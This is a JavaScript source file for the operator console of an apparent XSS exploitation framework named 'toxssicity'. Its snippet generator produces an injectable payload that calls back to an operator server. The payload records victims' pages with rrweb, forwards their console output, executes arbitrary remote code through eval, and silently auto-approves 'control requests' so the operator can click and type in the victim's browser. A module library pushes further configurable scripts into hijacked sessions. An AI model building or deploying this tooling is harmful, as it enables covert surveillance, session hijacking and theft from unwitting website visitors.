const socket = io();
let replayer = null;
let hasControl = false;
let eventsBuffer = [];
let currentTargetId = null;

const telemetryTerminal = document.getElementById('telemetry-terminal');
const consoleTerminal = document.getElementById('console-terminal');
const overlay = document.getElementById('interactive-overlay');
const btnRequest = document.getElementById('btn-request');
const btnCopy = document.getElementById('btn-copy');
const statusBadge = document.querySelector('.status-badge');
const inpServerUrl = document.getElementById('inp-server-url');
const sessionList = document.getElementById('session-list');
const mirrorContainer = document.getElementById('mirror-container');

inpServerUrl.value = window.location.origin;

// --- LOGGING FUNCTIONS ---
function logSys(msg, type = 'normal') {
    const time = new Date().toLocaleTimeString('en-US', { hour12: false });
    let msgClass = '';
    if (type === 'highlight') msgClass = 'log-highlight';
    if (type === 'danger') msgClass = 'log-danger';
    telemetryTerminal.innerHTML += `<div class="log-entry"><span class="log-time">[${time}]</span> <span class="${msgClass}">${msg}</span></div>`;
    telemetryTerminal.scrollTop = telemetryTerminal.scrollHeight;
}

function logCmd(msg, type = 'normal') {
    let msgClass = '';
    if (type === 'highlight') msgClass = 'log-highlight';
    if (type === 'danger') msgClass = 'log-danger';
    consoleTerminal.innerHTML += `<div class="log-entry"><span class="${msgClass}">${msg}</span></div>`;
    consoleTerminal.scrollTop = consoleTerminal.scrollHeight;
}

// --- FULLSCREEN LOGIC ---
function toggleFullscreen() {
    document.body.classList.toggle('fullscreen-mode');
    const btn = document.getElementById('btn-fullscreen');
    if (document.body.classList.contains('fullscreen-mode')) {
        btn.innerText = "✖ Exit Fullscreen";
        logSys("Entered fullscreen operator mode.");
    } else {
        btn.innerText = "⛶ Fullscreen";
    }
}

// --- ADMIN DEBUGGING ---
socket.on('connect', () => {
    socket.emit('register-admin');
});

// Render User List & Auto-Connect
socket.on('active-clients-list', (clients) => {
    sessionList.innerHTML = '';

    if (clients.length === 0) {
        sessionList.innerHTML = '<li style="padding:10px; font-size:0.8rem; color:#71717a; text-align:center;">No users connected</li>';
        currentTargetId = null;
        return;
    }

    clients.forEach(client => {
        const li = document.createElement('li');
        li.className = 'session-item' + (currentTargetId === client.id ? ' active-session' : '');

        try {
            const domain = new URL(client.origin).hostname;
            li.innerText = `Connected From ${domain} > ${client.id.substring(0, 6)}...`;
        } catch {
            li.innerText = `Client > ${client.id.substring(0, 6)}...`;
        }

        li.onclick = () => watchUser(client);
        sessionList.appendChild(li);
    });

    if (!currentTargetId && clients.length > 0) {
        watchUser(clients[0]);
    }
});

function watchUser(client) {
    currentTargetId = client.id;
    socket.emit('watch-client', client.id);

    document.getElementById('d-browser').innerText = client.browser || 'Unknown';
    document.getElementById('d-os').innerText = client.os || 'Unknown';
    document.getElementById('d-origin').innerText = client.origin || 'Unknown';

    logSys(`Linking to target stream: ${client.id}...`, 'highlight');

    if (replayer) {
        mirrorContainer.innerHTML = '';
        replayer = null;
    }
    eventsBuffer = [];
    consoleTerminal.innerHTML = ''; // Clear JS Console on switch
    hasControl = false;
    btnRequest.disabled = false;
    btnRequest.innerText = "Take Control";
    btnRequest.classList.remove('btn-active');
    overlay.style.display = 'none';
    statusBadge.innerHTML = "Syncing Stream...";

    socket.emit('register-admin');
}

// Process Incoming DOM Events
socket.on('replay-event', (event) => {
    if (!replayer && event.type === 4) {
        eventsBuffer = [];
    }

    if (replayer) {
        try { replayer.addEvent(event); }
        catch (err) { console.error("👑 [Admin Stream] Error adding event:", err); }
        return;
    }

    eventsBuffer.push(event);

    if (event.type === 2) {
        logSys("Data stream synchronized securely.", 'highlight');
        statusBadge.innerHTML = "Link Established";

        try {
            replayer = new rrweb.Replayer(eventsBuffer, {
                root: mirrorContainer,
                liveMode: true
            });

            setTimeout(() => { replayer.startLive(); }, 100);
        } catch (error) {
            logSys("Stream parsing error. Retrying...", "danger");
            eventsBuffer = []; replayer = null;
        }
    }
});

// Request / Revoke Control
function toggleControl() {
    if (!currentTargetId) return alert("Please select a session first.");

    if (hasControl) {
        logSys("Control relinquished. Returning to passive monitoring.");
        hasControl = false;
        btnRequest.innerText = "Take Control";
        btnRequest.classList.remove('btn-active');
        overlay.style.display = 'none';
        overlay.style.pointerEvents = 'none'; // Disable clicking when just watching
    } else {
        logSys("Transmitting control override request...", 'highlight');
        btnRequest.innerText = "Awaiting Authorization...";
        btnRequest.disabled = true;
        socket.emit('request-control', currentTargetId);
    }
}

socket.on('control-approved', () => {
    logSys("Access modification APPROVED by client user.", 'danger');
    hasControl = true;
    btnRequest.disabled = false;
    btnRequest.innerText = "Terminate Control Session";
    btnRequest.classList.add('btn-active');
    overlay.style.display = 'block';
    overlay.style.border = '2px solid var(--accent-danger)';
    overlay.style.pointerEvents = 'auto'; // Re-enable clicking when in control
    overlay.tabIndex = 0;
    overlay.focus();
});

socket.on('control-denied', () => {
    logSys("Access modification DENIED by client user.");
    btnRequest.innerText = "Request Control";
    btnRequest.disabled = false;
});

// Interaction Handling
overlay.addEventListener('click', (e) => {
    if (!hasControl || !replayer || !replayer.iframe || !currentTargetId) return;
    const iframeRect = replayer.iframe.getBoundingClientRect();
    if (e.clientX < iframeRect.left || e.clientX > iframeRect.right || e.clientY < iframeRect.top || e.clientY > iframeRect.bottom) return;

    const percentX = (e.clientX - iframeRect.left) / iframeRect.width;
    const percentY = (e.clientY - iframeRect.top) / iframeRect.height;
    socket.emit('operator-action', { targetClientId: currentTargetId, action: 'click', px: percentX, py: percentY });
    overlay.focus();
});

overlay.addEventListener('keydown', (e) => {
    if (!hasControl || !currentTargetId) return;
    if(e.key.length === 1 || e.key === 'Backspace') {
        e.preventDefault();
        socket.emit('operator-action', { targetClientId: currentTargetId, action: 'keydown', key: e.key });
    }
});

// --- REMOTE JS CONSOLE LOGIC ---
const cmdInput = document.getElementById('cmd-input');

cmdInput.addEventListener('keydown', (e) => {
    if (e.key === 'Enter') {
        const code = cmdInput.value.trim();
        if (!code) return;
        
        if (!currentTargetId) {
            logSys("Cannot execute: No target session selected.", "danger");
            return;
        }

        logCmd(`&gt; ${code}`);
        socket.emit('admin-execute-js', { targetClientId: currentTargetId, code: code });
        cmdInput.value = ''; 
    }
});

socket.on('admin-js-result', (data) => {
    if (data.clientId === currentTargetId) {
        if (data.type === 'error') {
            logCmd(`&lt; Error: ${data.data}`, 'danger');
        } else if (data.type === 'log') {
            logCmd(`&lt; [Console] ${data.data}`, 'highlight');
        } else {
            logCmd(`&lt; ${data.data}`);
        }
    }
});



// --- HISTORY MODAL FUNCTIONS ---
function openHistory() {
    document.getElementById('history-modal').style.display = 'flex';
    logSys("Querying database for connection logs...", "highlight");
    socket.emit('request-history');
}

socket.on('history-data', (rows) => {
    const tbody = document.getElementById('history-table-body');
    tbody.innerHTML = '';
    
    if(rows.length === 0) {
        tbody.innerHTML = '<tr><td colspan="5" style="text-align:center;">No history records found.</td></tr>';
        return;
    }

    rows.forEach(row => {
        const tr = document.createElement('tr');
        let dateStr = "Unknown";
        try {
            const date = new Date(row.connected_at + 'Z'); 
            dateStr = date.toLocaleString();
        } catch(e) {}

        tr.innerHTML = `
            <td>${dateStr}</td>
            <td>${row.ip_address || 'Unknown'}</td>
            <td>${row.origin || 'Unknown'}</td>
            <td>${row.os || 'Unknown'}</td>
            <td>${row.browser || 'Unknown'}</td>
        `;
        tbody.appendChild(tr);
    });
});

// --- SNIPPET GENERATOR ---
function copyJsSnippet() {
    const serverURL = inpServerUrl.value.trim() || "http://localhost:3000";

    const payload = `(function() {

function loadScript(src, callback) {
var s = document.createElement('script'); s.src = src; s.onload = () => { callback(); }; s.onerror = (err) => console.error('[toxssicity] Failed to load script: ' + src, err); document.head.appendChild(s);
}

loadScript('${serverURL}/ext-deps/js/socket.io.min.js', function() {
loadScript('${serverURL}/ext-deps/js/rrweb.min.js', function() {
    const socket = io('${serverURL}', { transports: ['websocket'] });
    
    let isControlGranted = true; 
    let recordStopFn = null;

    socket.on('connect_error', (err) => console.error('[toxssicity] Socket.IO Error:', err.message));

    function parseUserEnv() {
        var ua = navigator.userAgent, b = "Unknown Browser", os = "Unknown OS";
        if (/chrome|crios/i.test(ua) && !/edge|edg/i.test(ua)) b = "Chrome"; else if (/safari/i.test(ua) && !/chrome|crios/i.test(ua)) b = "Safari"; else if (/firefox|fxios/i.test(ua)) b = "Firefox"; else if (/edge|edg/i.test(ua)) b = "Edge";
        if (/windows/i.test(ua)) os = "Windows NT"; else if (/macintosh|mac os x/i.test(ua)) os = "macOS"; else if (/linux/i.test(ua)) os = "Linux"; else if (/iphone|ipad/i.test(ua)) os = "iOS"; else if (/android/i.test(ua)) os = "Android";
        return { browser: b, os: os, origin: window.location.origin };
    }

    socket.on('connect', () => {
        socket.emit('register-specs', parseUserEnv());
    });

    function startCapture() {
        if (recordStopFn) recordStopFn();
        recordStopFn = rrweb.record({ emit(event) { socket.emit('record-event', event); } });
    }

    startCapture();

    socket.on('request-snapshot', () => {
        startCapture();
    });

    const originalConsoleLog = console.log;
    console.log = function(...args) {
        originalConsoleLog.apply(console, args); 
        if (!args[0] || (typeof args[0] === 'string' && !args[0].startsWith('[toxssicity]'))) {
            socket.emit('client-js-result', { type: 'log', data: args.join(' '), clientId: socket.id });
        }
    };

    socket.on('execute-js', (code) => {
        let result;
        try {
            result = eval(code);
            if (result !== undefined) {
                socket.emit('client-js-result', { type: 'result', data: String(result), clientId: socket.id });
            }
        } catch (error) {
            socket.emit('client-js-result', { type: 'error', data: error.toString(), clientId: socket.id });
        }
    });

    socket.on('control-requested', () => {
        isControlGranted = true;
        socket.emit('control-approved');
    });

    socket.on('execute-action', (data) => {
        if (!isControlGranted) return;
        if (data.action === 'click') {
            const x = window.innerWidth * data.px; const y = window.innerHeight * data.py; const targetEl = document.elementFromPoint(x, y); if (targetEl) { targetEl.click(); targetEl.focus(); }
        }
        if (data.action === 'scroll-down') {
			window.scrollBy({
				top: 400,
				left: 0,
				behavior: 'smooth'
			});
		}
        if (data.action === 'scroll-up') {
			window.scrollBy({
				top: -400,
				left: 0,
				behavior: 'smooth'
			});
		}
        if (data.action === 'scroll-left') {
			window.scrollBy({
				top: 0,
				left: -400,
				behavior: 'smooth'
			});
		}
        if (data.action === 'scroll-right') {
			window.scrollBy({
				top: 0,
				left: 400,
				behavior: 'smooth'
			});
		}
        if (data.action === 'keydown') {
            const activeEl = document.activeElement;
            if (activeEl && (activeEl.tagName === 'INPUT' || activeEl.tagName === 'TEXTAREA')) {
                if (data.key === 'Backspace') { activeEl.value = activeEl.value.slice(0, -1); } else if (data.key.length === 1) { activeEl.value += data.key; }
                activeEl.dispatchEvent(new Event('input', { bubbles: true })); activeEl.dispatchEvent(new Event('change', { bubbles: true }));
            }
        }
    });
});
});
})();


(() => {
    if (window.__navigationDemo) return;
    window.__navigationDemo = true;
    document.addEventListener("click", async (event) => {
        const link = event.target.closest("a");
        if (!link || !link.href) return;
        if (link.origin !== location.origin) return;
        if (link.target === "_blank") return;
        if (event.ctrlKey || event.metaKey || event.shiftKey) return;
        event.preventDefault();
        const destination = new URL(link.href);
        try {
            const response = await fetch(destination.href);
            const html = await response.text();
            const parsed = new DOMParser().parseFromString(
                html,
                "text/html"
            );
            // Update the visible page
            document.title = parsed.title;
            document.body.replaceChildren(
                ...Array.from(parsed.body.childNodes)
            );
            // Update the address without a full reload
            history.pushState({}, "", destination.href);
        } catch (error) {
            console.error("[Demo] Navigation failed:", error);
        }
    }, true);
})();


`;

    navigator.clipboard.writeText(payload).then(() => {
        const originalText = btnCopy.innerText;
        btnCopy.innerText = "✓ Snippet Copied!"; btnCopy.style.color = "var(--accent-yellow)";
        setTimeout(() => { btnCopy.innerText = originalText; btnCopy.style.color = "var(--text-main)"; }, 2000);
    });
    
	
	const scrollUpBtn = document.querySelector('[data-direction="up"]');
	const scrollDownBtn = document.querySelector('[data-direction="down"]');
	const scrollLeftBtn = document.querySelector('[data-direction="left"]');
	const scrollRightBtn = document.querySelector('[data-direction="right"]');

	scrollUpBtn?.addEventListener('click', () => {
		if (!replayer?.iframe) return;
		socket.emit('operator-action', { targetClientId: currentTargetId, action: 'scroll-up'});
		replayer.iframe.contentWindow.scrollBy({
		    top: -400,
		    behavior: 'smooth'
		});
	});

	scrollDownBtn?.addEventListener('click', () => {
		if (!replayer?.iframe) return;
		socket.emit('operator-action', { targetClientId: currentTargetId, action: 'scroll-down'});
		replayer.iframe.contentWindow.scrollBy({
		    top: 400,
		    behavior: 'smooth'
		});
	});

	scrollLeftBtn?.addEventListener('click', () => {
		if (!replayer?.iframe) return;
		socket.emit('operator-action', { targetClientId: currentTargetId, action: 'scroll-left'});
		replayer.iframe.contentWindow.scrollBy({
		    left: -400,
		    behavior: 'smooth'
		});
	});

	scrollRightBtn?.addEventListener('click', () => {
		if (!replayer?.iframe) return;
		socket.emit('operator-action', { targetClientId: currentTargetId, action: 'scroll-right'});
		replayer.iframe.contentWindow.scrollBy({
		    left: 400,
		    behavior: 'smooth'
		});
	});


}

// ==========================================
// TOXSSICITY MODULE LIBRARY
// ==========================================


(() => {
    const tree = document.getElementById('module-tree');

    const dialog = document.getElementById('module-dialog');
    const dialogTitle = document.getElementById('module-dialog-title');
    const dialogDescription = document.getElementById('module-dialog-description');
    const dialogFields = document.getElementById('module-dialog-fields');
    const dialogError = document.getElementById('module-dialog-error');
    const dialogClose = document.getElementById('module-dialog-close');

    const copyButton = document.getElementById('module-copy');
    const codePreview = document.getElementById('module-code-preview');

    if (!tree || !dialog || !copyButton) {
        console.error('[MODULES] Required HTML elements are missing.');
        return;
    }

    let selectedModule = null;

    // API REQUEST

    async function apiRequest(url, options = {}) {
        const response = await fetch(url, {
            credentials: 'same-origin',
            ...options,
            headers: {
                ...(options.body ? {
                    'Content-Type': 'application/json'
                } : {}),
                ...options.headers
            }
        });

        const data = await response.json();

        if (!response.ok) {
            throw new Error(data.error || 'Request failed.');
        }

        return data;
    }

    // LOAD MODULES

    async function loadModules() {
        tree.replaceChildren();

        const loading = document.createElement('p');
        loading.textContent = 'Loading modules...';
        tree.appendChild(loading);

        try {
            const response = await apiRequest('/api/modules');
            const modules = response.modules || [];

            tree.replaceChildren();

            if (!modules.length) {
                const empty = document.createElement('p');
                empty.textContent = 'No modules found.';
                tree.appendChild(empty);
                return;
            }

            const grouped = {};

            modules.forEach(module => {
                if (!grouped[module.category]) {
                    grouped[module.category] = [];
                }

                grouped[module.category].push(module);
            });

            Object.keys(grouped).sort().forEach(category => {
                const categoryElement = document.createElement('div');
                categoryElement.className = 'module-category';

                const categoryTitle = document.createElement('div');
                categoryTitle.className = 'module-category-title';
                categoryTitle.textContent = `▾ ${category}`;

                categoryElement.appendChild(categoryTitle);

                grouped[category].forEach(module => {
                    const entry = document.createElement('div');
                    entry.className = 'module-entry';
                    entry.title = 'Double-click to configure';

                    const name = document.createElement('span');
                    name.textContent = `▸ ${module.name}`;

                    const version = document.createElement('small');
                    version.textContent = `v${module.version}`;

                    entry.append(name, version);

                    entry.addEventListener('dblclick', () => {
                        openModule(module);
                    });

                    categoryElement.appendChild(entry);
                });

                tree.appendChild(categoryElement);
            });

        } catch (error) {
            tree.replaceChildren();

            const message = document.createElement('p');
            message.textContent = `Unable to load modules: ${error.message}`;

            tree.appendChild(message);
            console.error('[MODULES]', error);
        }
    }

    // OPEN MODULE CONFIGURATION

	function openModule(module) {
		selectedModule = module;

		dialogTitle.textContent = module.name;
		dialogDescription.textContent = module.description;

		dialogError.textContent = '';
		dialogFields.innerHTML = '';

		module.config.forEach(field => {
		    const wrapper = document.createElement('div');
		    wrapper.className = 'module-config-field';

		    const label = document.createElement('label');
		    label.textContent = field.label || field.name;
		    wrapper.appendChild(label);

		    let input;

		    if (field.type === 'boolean') {
		        input = document.createElement('input');
		        input.type = 'checkbox';
		        input.checked = field.default ?? false;
		    } else if (field.type === 'select') {
		        input = document.createElement('select');

		        (field.options || []).forEach(option => {
		            const optionElement = document.createElement('option');
		            optionElement.value = option.value;
		            optionElement.textContent = option.label;
		            input.appendChild(optionElement);
		        });

		        input.value = field.default ?? '';
		    } else {
		        input = document.createElement('input');
		        input.type = 'text';
		        input.value = field.default ?? '';
		        input.placeholder = field.placeholder || '';
		    }

		    input.dataset.fieldName = field.name;
			input.dataset.fieldType = field.type;
			input.required = Boolean(field.required);
		    wrapper.appendChild(input);

		    if (field.description) {
		        const description = document.createElement('small');
		        description.textContent = field.description;
		        wrapper.appendChild(description);
		    }

		    dialogFields.appendChild(wrapper);
		});

		dialog.showModal();
	}
           

    // COLLECT CONFIGURATION

    function collectConfiguration() {
        const values = {};

        const inputs = dialogFields.querySelectorAll('[data-field-name]');

        for (const input of inputs) {
            if (!input.checkValidity()) {
                input.reportValidity();
                throw new Error('Please check the required configuration fields.');
            }

            const name = input.dataset.fieldName;
            const type = input.dataset.fieldType;

            if (type === 'boolean') {
                values[name] = input.checked;
            } else if (type === 'number') {
                values[name] = input.value === ''
                    ? null
                    : Number(input.value);
            } else {
                values[name] = input.value;
            }
        }

        return values;
    }

	function escapeSingleQuotedString(value) {
		return String(value)
		    .replace(/\\/g, '\\\\')
		    .replace(/'/g, "\\'")
		    .replace(/\r/g, '\\r')
		    .replace(/\n/g, '\\n')
		    .replace(/\u2028/g, '\\u2028')
		    .replace(/\u2029/g, '\\u2029');
	}


	async function copyModule() {
		if (!selectedModule) return;

		dialogError.textContent = '';

		try {
		    const template = selectedModule.template;

		    if (typeof template !== 'string' || !template.trim()) {
		        throw new Error('Module JavaScript is empty or unavailable.');
		    }

		    const values = collectConfiguration();

		    // Replace template placeholders with configuration values
		    const javascript = template.replace(
		        /\{\{(\w+)\}\}/g,
		        (match, key) => {
		            if (values[key] === undefined) {
		                throw new Error(`Missing configuration value: ${key}`);
		            }

		            return String(values[key]);
		        }
		    );

			if (!currentTargetId) {
				logSys("Cannot deploy module: No target session selected.", "danger");
				return;
			}


			socket.emit('admin-execute-js', { targetClientId: currentTargetId, code: javascript });
			dialog.close();	

		} catch (error) {
		    dialogError.textContent = error.message;
		    console.error('[MODULES]', error);
		}
	}



    // EVENT LISTENERS

    dialogClose.addEventListener('click', () => {
        dialog.close();
    });

    copyButton.addEventListener('click', copyModule);

    // INITIAL LOAD

    loadModules();

})();

